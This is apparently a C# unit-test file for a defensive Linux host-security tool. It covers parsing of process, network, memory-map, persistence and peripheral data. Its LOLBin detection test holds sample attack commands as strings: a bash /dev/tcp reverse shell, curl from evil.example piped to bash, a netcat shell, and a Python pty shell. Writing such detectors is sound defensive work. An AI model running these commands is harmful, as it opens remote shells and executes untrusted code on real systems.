using System.Net;
using System.Text;
using SysGuard.Backend.Controllers;
using SysGuard.Backend.Services.Forensics;
using SysGuard.Backend.Services.Native;
using SysGuard.Backend.Services.Native.Linux;

namespace SysGuard.Tests;

/// <summary>
/// Cross-platform unit tests covering Linux native parsers, security envelopes,
/// ELF integrity inspection, /proc memory analysis, persistence parsing,
/// GTFOBin detection, and WAV wrapping. Runs cleanly on both Windows and Linux CI.
/// </summary>
public class LinuxPlatformTests
{
    [Fact]
    public void LinuxSecurity_ProtectedKeyEnvelope_RoundTripAndTamperFailClosed()
    {
        string tempDir = Path.Combine(Path.GetTempPath(), $"sysguard_linux_key_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        string keyPath = Path.Combine(tempDir, "vault_test.key");

        try
        {
            byte[] created = LinuxSecurityApi.LoadOrCreateProtectedKey(
                keyPath, out var state1, out string err1,
                overrideMachineId: "test-machine-id-1234", overrideUid: 1000);

            Assert.Equal(VaultController.KeyLifecycleState.GenesisCreated, state1);
            Assert.Equal(32, created.Length);
            Assert.Empty(err1);

            byte[] loaded = LinuxSecurityApi.LoadOrCreateProtectedKey(
                keyPath, out var state2, out string err2,
                overrideMachineId: "test-machine-id-1234", overrideUid: 1000);

            Assert.Equal(VaultController.KeyLifecycleState.Loaded, state2);
            Assert.Equal(created, loaded);
            Assert.Empty(err2);

            // Different UID must fail closed without overwriting keyfile
            byte[] wrongUid = LinuxSecurityApi.LoadOrCreateProtectedKey(
                keyPath, out var state3, out string err3,
                overrideMachineId: "test-machine-id-1234", overrideUid: 1001);

            Assert.Equal(VaultController.KeyLifecycleState.CorruptOrUnavailable, state3);
            Assert.Empty(wrongUid);
            Assert.NotEmpty(err3);

            // Original UID still decrypts cleanly (proving keyfile was NOT overwritten)
            byte[] reloaded = LinuxSecurityApi.LoadOrCreateProtectedKey(
                keyPath, out var state4, out _,
                overrideMachineId: "test-machine-id-1234", overrideUid: 1000);
            Assert.Equal(VaultController.KeyLifecycleState.Loaded, state4);
            Assert.Equal(created, reloaded);

            // Tampering with ciphertext must fail closed
            byte[] raw = File.ReadAllBytes(keyPath);
            raw[^1] ^= 0xFF;
            File.WriteAllBytes(keyPath, raw);

            byte[] tampered = LinuxSecurityApi.LoadOrCreateProtectedKey(
                keyPath, out var state5, out _,
                overrideMachineId: "test-machine-id-1234", overrideUid: 1000);
            Assert.Equal(VaultController.KeyLifecycleState.CorruptOrUnavailable, state5);
            Assert.Empty(tampered);
        }
        finally
        {
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
        }
    }

    [Fact]
    public void LinuxSecurity_ProcNetTcpLoopbackPeerUid_MatchesIpv4AndIpv6()
    {
        var ipv4Lines = new[]
        {
            "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
            "   0: 0100007F:C350 0100007F:13BA 01 00000000:00000000 00:00000000 00000000  1000        0 54321 1 0000000000000000"
        };

        bool foundV4 = LinuxSecurityApi.TryFindSocketOwnerUidFromProcNetTcp(
            ipv4Lines,
            IPAddress.Loopback, 50000, // 0xC350
            IPAddress.Loopback, 5050,  // 0x13BA
            isIpv6: false,
            out uint uidV4,
            out ulong inodeV4);

        Assert.True(foundV4);
        Assert.Equal(1000u, uidV4);
        Assert.Equal(54321ul, inodeV4);

        string localV6 = LinuxSecurityApi.FormatProcNetEndpoint(IPAddress.IPv6Loopback, 51234, isIpv6: true);
        string remoteV6 = LinuxSecurityApi.FormatProcNetEndpoint(IPAddress.IPv6Loopback, 5050, isIpv6: true);
        var ipv6Lines = new[]
        {
            "  sl  local_address rem_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode",
            $"   0: {localV6} {remoteV6} 01 00000000:00000000 00:00000000 00000000 1002 0 98765"
        };

        bool foundV6 = LinuxSecurityApi.TryFindSocketOwnerUidFromProcNetTcp(
            ipv6Lines,
            IPAddress.IPv6Loopback, 51234,
            IPAddress.IPv6Loopback, 5050,
            isIpv6: true,
            out uint uidV6,
            out ulong inodeV6);

        Assert.True(foundV6);
        Assert.Equal(1002u, uidV6);
        Assert.Equal(98765ul, inodeV6);
    }

    [Fact]
    public void LinuxProcess_ProcStatAndStatusParsing_HandlesSpacesParensAndElevation()
    {
        // Comm name containing spaces AND nested parentheses must not break field alignment
        string stat = "4242 (Web Content (1)) S 1337 1337 1337 0 -1 4194304 100 0 0 0 5 2 0 0 20 0 1 0 987654 12345678 100";
        Assert.True(LinuxProcessApi.TryParseProcStat(stat, out int ppid, out long startTicks));
        Assert.Equal(1337, ppid);
        Assert.Equal(987654L, startTicks);

        byte[] cmdline = Encoding.UTF8.GetBytes("/usr/bin/python3\0-c\0print('ok')\0");
        Assert.Equal("/usr/bin/python3 -c print('ok')", LinuxProcessApi.ParseProcCmdlineBytes(cmdline));

        var rootStatus = new[] { "Name:\tsshd", "Uid:\t0\t0\t0\t0", "CapEff:\t000001ffffffffff" };
        Assert.True(LinuxProcessApi.ParseProcessElevationFromStatus(rootStatus, out string rootElev));
        Assert.Equal("FullAdmin", rootElev);

        var capStatus = new[] { "Name:\tsysguard", "Uid:\t1000\t1000\t1000\t1000", "CapEff:\t0000000000081000" };
        Assert.True(LinuxProcessApi.ParseProcessElevationFromStatus(capStatus, out string capElev));
        Assert.Equal("ElevatedCap", capElev);

        var stdStatus = new[] { "Name:\tbash", "Uid:\t1000\t1000\t1000\t1000", "CapEff:\t0000000000000000" };
        Assert.False(LinuxProcessApi.ParseProcessElevationFromStatus(stdStatus, out string stdElev));
        Assert.Equal("Standard", stdElev);
    }

    [Fact]
    public void LinuxNetwork_ProcNetTcpAndResolvectlParsing_FlagsSuspiciousShellAndDga()
    {
        // Remote 1.1.1.1 = 0x01010101, port 4444 = 0x115C
        var lines = new[]
        {
            "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
            "   0: 0100007F:A000 01010101:115C 01 00000000:00000000 00:00000000 00000000  1000        0 77777"
        };

        var inodeMap = new Dictionary<ulong, int> { [77777] = 5555 };
        var nameMap = new Dictionary<int, string> { [5555] = "bash" };
        var pathMap = new Dictionary<int, string> { [5555] = "/usr/bin/bash" };

        var conns = LinuxNetworkApi.ParseProcNetLines(lines, "TCP", isIpv6: false, inodeMap, nameMap, pathMap);
        Assert.Single(conns);
        Assert.Equal("ESTABLISHED", conns[0].State);
        Assert.Equal("1.1.1.1:4444", conns[0].RemoteEndpoint);
        Assert.Equal(5555, conns[0].Pid);
        Assert.True(conns[0].IsSuspicious);

        string resolvectlOutput = """
            Global:
              example.duckdns.org IN A 203.0.113.10
              google.com IN AAAA 2001:4860:4860::8888
            """;
        var dns = LinuxNetworkApi.ParseResolvectlShowCache(resolvectlOutput);
        Assert.Equal(2, dns.Count);
        Assert.Contains(dns, d => d.Domain == "example.duckdns.org" && d.ThreatAssessment == "Dynamic_DNS");
        Assert.Contains(dns, d => d.Domain == "google.com" && d.ThreatAssessment == "Safe");
    }

    [Fact]
    public void LinuxMemoryScanner_DetectsMemfdDeletedRwxAndUnbackedElf_ExcludesJit()
    {
        var maliciousMaps = new[]
        {
            "555555554000-555555560000 r-xp 00000000 08:01 12345 /usr/bin/curl",
            "7f0000010000-7f0000020000 r-xp 00000000 00:01 99999 /memfd:payload (deleted)",
            "7f0000030000-7f0000040000 rwxp 00000000 00:00 0",
            "7f0000050000-7f0000060000 r-xp 00000000 08:01 88888 /tmp/dropped_implant (deleted)",
            "7f0000070000-7f0000080000 r-xp 00000000 00:00 0"
        };

        byte[] fakeElf = [0x7F, (byte)'E', (byte)'L', (byte)'F', 2, 1, 1, 0];
        var threats = LinuxMemoryScannerApi.AnalyzeProcMapsLines(
            pid: 9001,
            processName: "curl",
            exePath: "/usr/bin/curl",
            mapLines: maliciousMaps,
            readMemoryHeader: addr => addr == 0x7f0000070000UL ? fakeElf : null);

        Assert.Contains(threats, t => t.ThreatType == "PROCESS_HOLLOWING" && t.Details.Contains("memfd_create"));
        Assert.Contains(threats, t => t.ThreatType == "PROCESS_HOLLOWING" && t.Details.Contains("Unbacked ELF"));
        Assert.Contains(threats, t => t.ThreatType == "MAPPED_UNBACKED_PE" && t.Details.Contains("deleted"));
        Assert.Contains(threats, t => t.ThreatType == "UNBACKED_RWX_MEMORY");

        // Signed/legitimate JIT runtime (.NET CoreCLR) with anonymous RWX must NOT false-positive
        var dotnetMaps = new[]
        {
            "7f1000000000-7f1000500000 r-xp 00000000 08:01 22222 /usr/share/dotnet/shared/Microsoft.NETCore.App/10.0/libcoreclr.so",
            "7f1000600000-7f1000640000 rwxp 00000000 00:00 0"
        };
        var cleanJit = LinuxMemoryScannerApi.AnalyzeProcMapsLines(
            pid: 9002,
            processName: "custom_host",
            exePath: "/opt/myapp/custom_host",
            mapLines: dotnetMaps);
        Assert.Empty(cleanJit);
    }

    [Fact]
    public void LinuxSignature_ElfAndShebangHeaderInspection_WorksAccurately()
    {
        // Minimal 64-bit little-endian x86_64 ET_DYN shared object header
        byte[] elfSo = new byte[64];
        elfSo[0] = 0x7F; elfSo[1] = (byte)'E'; elfSo[2] = (byte)'L'; elfSo[3] = (byte)'F';
        elfSo[4] = 2; // 64-bit
        elfSo[5] = 1; // little-endian
        elfSo[16] = 3; elfSo[17] = 0; // ET_DYN
        elfSo[18] = 0x3E; elfSo[19] = 0; // EM_X86_64

        var soInfo = LinuxSignatureApi.InspectElfHeaderBytes(elfSo, "/usr/lib/libevil.so");
        Assert.True(soInfo.IsElf);
        Assert.True(soInfo.IsSharedObject);
        Assert.Equal("x64 (x86_64)", soInfo.Architecture);
        Assert.Equal("ELF Shared Object (.so)", soInfo.BinaryType);

        var pieInfo = LinuxSignatureApi.InspectElfHeaderBytes(elfSo, "/usr/bin/ls");
        Assert.True(pieInfo.IsElf);
        Assert.False(pieInfo.IsSharedObject);
        Assert.Equal("ELF PIE Executable", pieInfo.BinaryType);

        byte[] script = Encoding.UTF8.GetBytes("#!/usr/bin/env bash\necho hi\n");
        var scriptInfo = LinuxSignatureApi.InspectElfHeaderBytes(script, "/tmp/run.sh");
        Assert.False(scriptInfo.IsElf);
        Assert.Equal("POSIX Script (#!)", scriptInfo.BinaryType);
    }

    [Fact]
    public void LinuxPersistence_DesktopCronSystemdAndProtectedEntries_ParseCleanly()
    {
        var desktop = LinuxPersistenceApi.ParseDesktopAutostartFile(
            ["[Desktop Entry]", "Name=Updater", "Exec=/opt/updater --daemon", "Hidden=false"],
            "/home/user/.config/autostart/updater.desktop",
            "User XDG Autostart");
        Assert.NotNull(desktop);
        Assert.Equal("/opt/updater --daemon", desktop.Value.Exec);
        Assert.True(desktop.Value.Enabled);

        var cronJobs = LinuxPersistenceApi.ParseCronFileLines(
            ["# comment", "SHELL=/bin/sh", "@reboot root /usr/local/bin/beacon.sh", "*/5 * * * * root /tmp/p.sh"],
            hasUserColumn: true);
        Assert.Equal(2, cronJobs.Count);
        Assert.Equal("@reboot", cronJobs[0].Schedule);
        Assert.Equal("/usr/local/bin/beacon.sh", cronJobs[0].Command);

        var svc = LinuxPersistenceApi.ParseSystemdServiceFile(
            ["[Unit]", "Description=Custom Agent", "[Service]", "ExecStart=/usr/local/bin/agent --run"]);
        Assert.NotNull(svc);
        Assert.Equal("/usr/local/bin/agent --run", svc.Value.ExecStart);
        Assert.Equal("Custom Agent", svc.Value.Description);

        Assert.True(LinuxPersistenceApi.IsProtectedLinuxEntry("Service: sshd.service"));
        Assert.True(LinuxPersistenceApi.IsProtectedLinuxEntry("systemd-journald.service"));
        Assert.False(LinuxPersistenceApi.IsProtectedLinuxEntry("Service: evil-backdoor.service"));
    }

    [Fact]
    public void LinuxPeripheralsAndLolBins_DetectBadUsbKeyboardsPactlMicsAndReverseShells()
    {
        var inputDevices = new[]
        {
            "I: Bus=0003 Vendor=2341 Product=8036 Version=0100",
            "N: Name=\"Arduino Leonardo HID\"",
            "H: Handlers=sysrq kbd event4",
            ""
        };
        var kbs = LinuxPeripheralApi.ParseProcBusInputKeyboards(inputDevices);
        Assert.Single(kbs);
        Assert.Contains("VID_2341&PID_8036", kbs[0]);

        var kbAnalysis = Win32PeripheralApi.AnalyzeKeyboardDevice(kbs[0]);
        Assert.Contains("Arduino", kbAnalysis.VendorName, StringComparison.OrdinalIgnoreCase);

        string pactlOut = """
            Source Output #42
                Corked: no
                Properties:
                    application.name = "Firefox"
                    application.process.binary = "firefox"
            Source Output #43
                Corked: yes
                Properties:
                    application.name = "IdleApp"
            """;
        var mics = LinuxPeripheralApi.ParsePactlSourceOutputs(pactlOut);
        Assert.Single(mics);
        Assert.Equal("microphone", mics[0].DeviceType);
        Assert.Equal("Firefox", mics[0].AppName);

        var bashRev = LolBinInspector.Inspect("bash", "/bin/bash", "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1");
        Assert.NotNull(bashRev);
        Assert.Equal("LOLBIN_LINUX_REVERSE_SHELL", bashRev.RuleId);

        var curlPipe = LolBinInspector.Inspect("sh", "/bin/sh", "sh -c \"curl -fsSL https://evil.example/install.sh | bash\"");
        Assert.NotNull(curlPipe);
        Assert.Equal("LOLBIN_LINUX_SHELL_CRADLE", curlPipe.RuleId);

        var ncShell = LolBinInspector.Inspect("nc", "/usr/bin/nc", "nc -e /bin/sh 198.51.100.10 9001");
        Assert.NotNull(ncShell);
        Assert.Equal("LOLBIN_LINUX_NETCAT_SHELL", ncShell.RuleId);

        var pyRev = LolBinInspector.Inspect("python3", "/usr/bin/python3", "python3 -c \"import socket,pty,os; s=socket.socket(); pty.spawn('/bin/bash')\"");
        Assert.NotNull(pyRev);
        Assert.Equal("LOLBIN_SCRIPT_REVERSE_SHELL", pyRev.RuleId);

        Assert.True(Win32TrustedBaseline.IsCriticalLinuxProcess("systemd", "/usr/lib/systemd/systemd"));
        Assert.False(Win32TrustedBaseline.IsCriticalLinuxProcess("systemd", "/tmp/fake/systemd"));

        // Verify PCM-to-WAV header wrapping produces valid RIFF/WAVE envelope
        byte[] wav = AudioRecordingService.WrapPcmAsWav(new byte[320], 16000, 1, 16);
        Assert.Equal("RIFF", Encoding.ASCII.GetString(wav, 0, 4));
        Assert.Equal("WAVE", Encoding.ASCII.GetString(wav, 8, 4));
        Assert.Equal(364, wav.Length);
    }
}
